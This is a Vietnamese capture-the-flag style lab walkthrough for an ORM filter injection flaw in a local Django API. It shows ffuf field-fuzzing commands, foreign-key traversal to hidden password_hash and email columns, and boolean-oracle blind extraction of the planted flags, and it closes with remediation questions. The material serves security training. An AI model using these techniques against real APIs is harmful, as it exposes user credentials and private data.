## Ethical Use (Read First)

- Run this lab only on localhost or in a private Docker network.
- Do not expose any service from this lab to the public Internet.
- Do not test these techniques on external systems without explicit written
  authorization.
- Treat all flags/secrets as training data and focus on remediation after
  reproduction.

---

# Lab 02 — ORM Leaking More Than You Joined For

## Attack Walkthrough

### Phase 1 — Surface Discovery

#### 1.1 Field Enumeration via HTTP Status Oracle

Mục tiêu: xác định endpoint có cho phép filter theo field tùy ý không.

Django ORM phân biệt hai trường hợp rõ ràng:

| Trường hợp | HTTP Status | Ý nghĩa |
|---|---|---|
| Field tồn tại trong model | 200 OK | Field hợp lệ — có thể khai thác |
| Field không tồn tại | 400 Bad Request | Field bị từ chối |

Đây chính là **oracle**: chỉ cần quan sát status code là biết field có tồn tại
trong schema hay không — không cần đọc response body.

```bash
ffuf -u 'http://localhost:5002/api/stories/search/?filter_field=FUZZ&filter_value=%' \
     -w wordlist.txt \
     -mc 200
```

```
description   [Status: 200, Size: 2, Words: 1, Lines: 1, Duration: 36ms]
genre         [Status: 200, Size: 2, Words: 1, Lines: 1, Duration: 38ms]
title         [Status: 200, Size: 2, Words: 1, Lines: 1, Duration: 27ms]
:: Progress: [6453/6453] :: Job [1/1] :: 602 req/sec :: Duration: [0:00:11]
```

> **Lưu ý:** `Size: 2` tương đương response body `[]` — không có kết quả nhưng
> field vẫn hợp lệ. Đây là dấu hiệu quan trọng: **200 + body rỗng ≠ an toàn**.

---

#### 1.2 Response Structure Analysis

Intercept một request tìm kiếm bình thường bằng Burp Suite để đọc cấu trúc
response:

```
GET /api/stories/search/?filter_field=title__icontains&filter_value=One HTTP/1.1
Host: localhost:5002
```

```json
[
  {
    "id": 2,
    "title": "One Piece: Vua Hải Tặc",
    "description": "Hành trình tìm kho báu One Piece của Monkey D. Luffy.",
    "genre": "manga",
    "author": {
      "id": 1,
      "username": "alice_writer",
      "role": "admin"
    },
    "published_at": "2026-04-14T12:50:32.612021+07:00"
  }
]
```

**Quan sát:**

- Response header `Server: WSGIServer/0.2 CPython/3.12.13` xác nhận stack
  là **Python/Django** — ORM sử dụng là Django ORM với `__` lookup syntax.
- Field `author` là một **object lồng nhau**, không phải string đơn giản
  → khả năng cao đây là Foreign Key trỏ sang bảng riêng.
- API trả về `id`, `username`, `role` của author nhưng **không trả về
  `email`, `password_hash`** → tồn tại các cột ẩn không được serialize.

---

#### 1.3 FK Traversal Confirmation

Xác nhận suy luận: nếu `author` là FK thì Django ORM phải cho phép filter
theo `author__id`.

```
GET /api/stories/search/?filter_field=author__id&filter_value=1
```

```json
[
  {
    "id": 1,
    "title": "Naruto: Đường Đến Hokage",
    "author": { "id": 1, "username": "alice_writer", "role": "admin" },
    ...
  },
  ...
]
```

> **Confirmed:** `author__id` trả về 200 OK với data → endpoint **không có
> whitelist** và cho phép traverse sang bảng liên kết qua FK.

---

### Phase 2 — Secret Discovery (Cross-table Enumeration)

#### 2.1 Enumerate Hidden Columns trong bảng `users`

Sử dụng Django ORM `__` prefix để fuzz các cột ẩn của bảng `users` thông qua
FK `author`:

```bash
ffuf -u 'http://localhost:5002/api/stories/search/?filter_field=author__FUZZ&filter_value=%' \
     -w wordlist.txt \
     -mc 200
```

```
email          [Status: 200, Size: 2, Words: 1, Lines: 1, Duration: 41ms]
password_hash  [Status: 200, Size: 2, Words: 1, Lines: 1, Duration: 29ms]
role           [Status: 200, Size: 2, Words: 1, Lines: 1, Duration: 22ms]
username       [Status: 200, Size: 2, Words: 1, Lines: 1, Duration: 35ms]
```

**Phát hiện:** `author__password_hash` trả về 200 → cột `password_hash` tồn
tại trong bảng `users` và **có thể dùng làm filter condition** — dù API
response không bao giờ trả về giá trị của nó.

---

#### 2.2 Flag Extraction — Task 2

Kiểm tra xem `password_hash` có chứa flag không:

```
GET /api/stories/search/?filter_field=author__password_hash__icontains&filter_value=FLAG{
```

Response trả về **200 OK + data** → xác nhận `password_hash` của ít nhất một
user có chứa chuỗi `FLAG{`.


### Phase 3 — Blind Extraction (Boolean Oracle)

#### 3.1 Extract password_hash của tất cả user

Sau khi xác nhận `author__password_hash` tồn tại và có chứa flag, tiến hành
extract toàn bộ giá trị bằng **boolean oracle** với `__startswith`.

Cơ chế:

```
oracle("$2b") → 200 + data  → prefix đúng, tiếp tục
oracle("$2c") → 200 + []    → prefix sai, thử ký tự khác
```

Script tự động hoá quá trình này trên charset

```bash
python3 tests/fuzzing.py
```

```
  alice_writer : $2b$12$abcdefghij.FLAG{1st_flag_orm_user_leak}.hashedXXXXXXXX
  bob_novelist : $2b$12$mnopqrstuv.HASHED_BOB_NO_FLAG.hashedYYYYYYYY
  charlie_manga: $2b$12$wxyzabcdef.HASHED_CHARLIE_NO_FLAG.hashedZZZZZZ
  diana_mod    : $2b$12$ghijklmnop.HASHED_DIANA_NO_FLAG.hashedAAAAAAAA
```

> **Flag 1 tìm thấy:** `FLAG{1st_flag_orm_user_leak}`

---

### Phase 4 — Second-table Discovery
Làm tương tự với bảng `stories` để tìm cột ẩn nào đó có chứa flag thứ hai. Sau đó dùng boolean oracle để extract giá trị.

> **Flag 2 tìm thấy:** `FLAG{2nd_flag_orm_secret_leak}`

---

## Câu hỏi thảo luận

1. Vì sao chỉ giới hạn trường trong JSON response không ngăn được ORM leak?
2. Sự khác nhau giữa oracle, side-channel và logic gap trong Lab 02 là gì?
3. Tại sao kiểm tra segment đầu của biểu thức có thể cho kết quả khác với parser ORM?
4. Biện pháp nào xóa nguyên nhân gốc, và biện pháp nào chỉ làm suy luận tốn kém hơn?
5. Một trường mới được thêm vào model cần đi qua quy trình nào trước khi được phép dùng làm bộ lọc công khai?
